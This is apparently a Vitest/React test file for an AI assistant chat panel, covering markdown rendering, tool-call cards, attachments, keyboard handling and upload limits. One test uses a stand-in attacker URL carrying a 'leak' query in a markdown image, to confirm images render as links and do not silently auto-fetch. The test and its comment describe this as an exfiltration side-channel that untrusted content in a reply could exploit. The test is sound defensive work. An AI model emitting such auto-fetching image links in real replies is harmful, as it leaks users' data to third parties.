import { cleanup, fireEvent, render, screen, waitFor } from '@testing-library/react'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'

import { ApiError, api } from '../api/client'
import type { TurnView } from '../api/assistantTypes'
import type { UserSettings } from '../api/userTypes'
import type { MutationResponse } from '../api/types'
import { useAssistantStore } from '../store/assistantStore'
import { useCanvasStore } from '../store/canvasStore'
import { useToastStore } from '../store/toastStore'
import { useUserStore } from '../store/userStore'
import { useWindowStore } from '../store/windowStore'
import { AssistantPanel } from './AssistantPanel'

const user: UserSettings = {
  version: 1,
  appearance: { theme: 'auto', accent: 'blue', text_size: 'default' },
  pins: [],
}

const turn = (overrides: Partial<TurnView> & { turn_id: string }): TurnView => ({
  project: 'demo',
  status: 'finished',
  created_at: '2026-09-16T10:00:00Z',
  finished_at: '2026-09-16T10:00:30Z',
  requested_by: { kind: 'user', id: 'local' },
  model: 'fake-assistant',
  user_text: 'add an agent',
  attachments: [],
  reply_text: null,
  messages: [],
  changes: [],
  changelog: 'no changes',
  reason: null,
  steps: [],
  ...overrides,
})

/** Seeds the store the way a socket session leaves it: these turns, and
 *  `seq` as the high-water mark. */
function seedTurns(turns: TurnView[], seq = 0) {
  useAssistantStore.setState({ turns: Object.fromEntries(turns.map((t) => [t.turn_id, t])), seq })
}

beforeEach(() => {
  useAssistantStore.getState().resetTurns()
  useCanvasStore.getState().reset()
  useWindowStore.getState().reset()
  useToastStore.getState().reset()
  useUserStore.setState({ settings: user })
})

afterEach(() => {
  cleanup()
  vi.restoreAllMocks()
})

describe('AssistantPanel', () => {
  it('renders a reply as markdown and skips a blank entry', () => {
    seedTurns(
      [turn({ turn_id: 't1', messages: ['', 'I wrote **report.md** for you.'] })],
      1,
    )
    const { container } = render(<AssistantPanel projectId="demo" />)

    expect(container.querySelector('strong')?.textContent).toBe('report.md')
    // The blank entry rendered nothing — exactly one reply div exists.
    expect(container.querySelectorAll('.turn-reply')).toHaveLength(1)
  })

  it('opens a web link of a reply in a new tab', () => {
    seedTurns([turn({ turn_id: 't1', messages: ['See [the docs](https://example.com/docs).'] })], 1)
    render(<AssistantPanel projectId="demo" />)
    const link = screen.getByRole('link', { name: 'the docs' })
    expect(link.getAttribute('target')).toBe('_blank')
    expect(link.getAttribute('rel')).toBe('noopener noreferrer')
  })

  it('opens a project file a reply links to in a file window', async () => {
    vi.spyOn(api, 'listFolder').mockRejectedValue(new ApiError(404, 'not_found', 'not a folder'))
    seedTurns([turn({ turn_id: 't1', messages: ['See [the report](files/report.md).'] })], 1)
    render(<AssistantPanel projectId="demo" />)
    fireEvent.click(screen.getByRole('button', { name: 'the report' }))
    await vi.waitFor(() => expect(useWindowStore.getState().windows['files/report.md']).toBeDefined())
  })

  // Fix round 1, Important 1: an <img> left as one auto-fetches the instant
  // the reply renders — no click, no confirmation, a silent side-channel a
  // reply's own (untrusted) source could exploit.
  it('renders a markdown image as a link, never an <img> (no auto-fetch)', () => {
    seedTurns(
      [turn({ turn_id: 't1', messages: ['![diagram](http://attacker.example/x.png?leak=1)'] })],
      1,
    )
    const { container } = render(<AssistantPanel projectId="demo" />)

    expect(container.querySelector('img')).toBeNull()
    const link = screen.getByRole('link', { name: 'image: diagram ↗' })
    expect(link.getAttribute('href')).toBe('http://attacker.example/x.png?leak=1')
    expect(link.getAttribute('target')).toBe('_blank')
    expect(link.getAttribute('rel')).toBe('noopener noreferrer')
  })

  it('shows the footer of a finished turn: the time only', () => {
    seedTurns([turn({ turn_id: 't1' })], 1)
    render(<AssistantPanel projectId="demo" />)
    expect(screen.getByTestId('turn-footer').querySelector('.wc-turn-summary')?.textContent).toBe('30 s')
  })

  it('renders a tool call/result as a card, collapsed by default', () => {
    seedTurns(
      [
        turn({
          turn_id: 't1',
          steps: [
            { kind: 'tool_call', text: 'add_node {"type": "agent"}', tool: 'add_node', is_error: false },
            { kind: 'tool_result', text: 'add_node: ok — created n1', tool: 'add_node', is_error: false },
          ],
        }),
      ],
      1,
    )
    render(<AssistantPanel projectId="demo" />)

    // The outer steps disclosure is itself collapsed for a finished turn.
    fireEvent.click(screen.getByRole('button', { name: '▸ 2 steps' }))

    expect(screen.getByText('add_node')).toBeTruthy()
    expect(screen.getByText('add_node — ok')).toBeTruthy()
    expect(screen.queryByText('add_node {"type": "agent"}')).toBeNull()

    fireEvent.click(screen.getByText('add_node'))
    expect(screen.getByText('add_node {"type": "agent"}')).toBeTruthy()
  })

  it('shows a sent turn\'s attachments, with the image notice on a picture', () => {
    seedTurns(
      [turn({ turn_id: 't1', attachments: ['files/report.md', 'files/photo.png'] })],
      1,
    )
    render(<AssistantPanel projectId="demo" />)

    expect(screen.getByRole('button', { name: 'report.md' })).toBeTruthy()
    expect(screen.getByRole('button', { name: 'photo.png' })).toBeTruthy()
    expect(screen.getByText("the Assistant gets the file's path")).toBeTruthy()

    fireEvent.click(screen.getByRole('button', { name: 'report.md' }))
    expect(useWindowStore.getState().windows['files/report.md']).toBeDefined()
  })

  it('Enter sends; Shift+Enter does not', () => {
    const startSpy = vi.spyOn(api, 'startTurn').mockResolvedValue(turn({ turn_id: 't1', user_text: 'hello' }))
    render(<AssistantPanel projectId="demo" />)

    const textarea = screen.getByPlaceholderText('Ask the Assistant')
    fireEvent.change(textarea, { target: { value: 'hello' } })
    fireEvent.keyDown(textarea, { key: 'Enter', shiftKey: true })
    expect(startSpy).not.toHaveBeenCalled()

    fireEvent.keyDown(textarea, { key: 'Enter' })
    expect(startSpy).toHaveBeenCalledWith('demo', 'hello', [])
  })

  // Fix round 1, Important 3: an IME (typing Japanese, Chinese, Korean, …)
  // commits its candidate with an Enter that must land in the text, not
  // submit the turn — `isComposing` is still true on that keydown.
  it('a composing Enter (IME) does not send', () => {
    const startSpy = vi.spyOn(api, 'startTurn').mockResolvedValue(turn({ turn_id: 't1' }))
    render(<AssistantPanel projectId="demo" />)

    const textarea = screen.getByPlaceholderText('Ask the Assistant')
    fireEvent.change(textarea, { target: { value: 'こんにちは' } })
    fireEvent.keyDown(textarea, { key: 'Enter', isComposing: true })
    expect(startSpy).not.toHaveBeenCalled()
  })

  it('keeps the draft when sending fails', async () => {
    vi.spyOn(api, 'startTurn').mockRejectedValue(new Error('offline'))
    render(<AssistantPanel projectId="demo" />)

    const textarea = screen.getByPlaceholderText('Ask the Assistant') as HTMLTextAreaElement
    fireEvent.change(textarea, { target: { value: 'hello' } })
    fireEvent.keyDown(textarea, { key: 'Enter' })

    await waitFor(() => expect(useToastStore.getState().toasts).toHaveLength(1))
    expect(textarea.value).toBe('hello')
  })

  it('attaches a project file from the + menu, and sends it with the turn', async () => {
    vi.spyOn(api, 'fileIndex').mockImplementation(async (_p, root) => ({
      root,
      truncated: false,
      paths: root === 'files' ? ['files/plan.md'] : [],
    }))
    const startSpy = vi.spyOn(api, 'startTurn').mockResolvedValue(turn({ turn_id: 't1' }))
    render(<AssistantPanel projectId="demo" />)

    fireEvent.click(screen.getByRole('button', { name: 'Add' }))
    fireEvent.click(screen.getByRole('menuitem', { name: 'Attach a project file…' }))
    fireEvent.click(await screen.findByRole('option', { name: /plan\.md/ }))
    expect(screen.getByRole('button', { name: /Remove plan.md/ })).toBeTruthy()

    const textarea = screen.getByPlaceholderText('Ask the Assistant')
    fireEvent.change(textarea, { target: { value: 'use this' } })
    fireEvent.keyDown(textarea, { key: 'Enter' })

    expect(startSpy).toHaveBeenCalledWith('demo', 'use this', ['files/plan.md'])
  })

  // Fix round 1, Important 2: the cap must be checked before any file is
  // imported — an import writes to disk, creates a canvas Input node and a
  // history entry, so refusing after the fact would still have done all of
  // that for a file the turn was never going to carry.
  it('refuses the whole upload when it would cross the attachment cap, before any import', async () => {
    const importSpy = vi.spyOn(api, 'importFiles')
    render(<AssistantPanel projectId="demo" />)

    const fileInput = screen.getByLabelText('Upload a file') as HTMLInputElement
    const files = Array.from({ length: 21 }, (_, i) => new File(['x'], `f${i}.txt`))
    fireEvent.change(fileInput, { target: { files } })

    await waitFor(() => expect(useToastStore.getState().toasts).toHaveLength(1))
    expect(useToastStore.getState().toasts[0].message).toBe(
      'A turn may carry at most 20 attachments (0 already attached); none of these 21 were uploaded.',
    )
    expect(importSpy).not.toHaveBeenCalled()
  })

  it('shows the working spark at the end of a running turn', () => {
    seedTurns([turn({ turn_id: 't1', status: 'running', finished_at: null })], 1)
    render(<AssistantPanel projectId="demo" />)
    expect(screen.getByTestId('working-indicator')).toBeTruthy()
    expect(screen.queryByTestId('turn-footer')).toBeNull()
  })

  it('shows a Load older button when more turns remain and the list does not overflow', async () => {
    useAssistantStore.getState().resyncTurns([turn({ turn_id: 't1' })], true)
    const olderSpy = vi.spyOn(api, 'listTurns').mockResolvedValue({
      turns: [turn({ turn_id: 't0', created_at: '2026-09-16T09:00:00Z' })],
      has_more: false,
    })
    render(<AssistantPanel projectId="demo" />)

    const button = screen.getByRole('button', { name: 'Load older' })
    fireEvent.click(button)
    await waitFor(() => expect(olderSpy).toHaveBeenCalledWith('demo', 't1'))
  })

  it('sends importFiles-derived attachments via the mutation response, not the file name', async () => {
    const mutation: MutationResponse = {
      project: {
        id: 'demo',
        canvas: {
          nodes: [
            { id: 'n1', type: 'input', label: 'photo.png', path: 'files/photo-1.png', status: 'ok', description: null, parent: null, position: { x: 80, y: 80 }, resolved_path: null, stale: null, template_error: null, stage_folders: [], stages_not_on_canvas: [], stages_error: null },
          ],
          edges: [],
        },
        not_on_canvas: [], not_on_canvas_hidden: 0, agents_not_on_canvas: [], agents_not_on_canvas_hidden: 0, not_declared: [], not_declared_hidden: 0,
      },
      node_id: null,
      edge_id: null, renamed: {},
    }
    vi.spyOn(api, 'importFiles').mockResolvedValue(mutation)
    const startSpy = vi.spyOn(api, 'startTurn').mockResolvedValue(turn({ turn_id: 't1' }))
    render(<AssistantPanel projectId="demo" />)

    const fileInput = screen.getByLabelText('Upload a file') as HTMLInputElement
    const file = new File(['x'], 'photo.png', { type: 'image/png' })
    fireEvent.change(fileInput, { target: { files: [file] } })

    expect(await screen.findByText('photo-1.png')).toBeTruthy()

    const textarea = screen.getByPlaceholderText('Ask the Assistant')
    fireEvent.change(textarea, { target: { value: 'look at this' } })
    fireEvent.keyDown(textarea, { key: 'Enter' })
    expect(startSpy).toHaveBeenCalledWith('demo', 'look at this', ['files/photo-1.png'])
  })
})
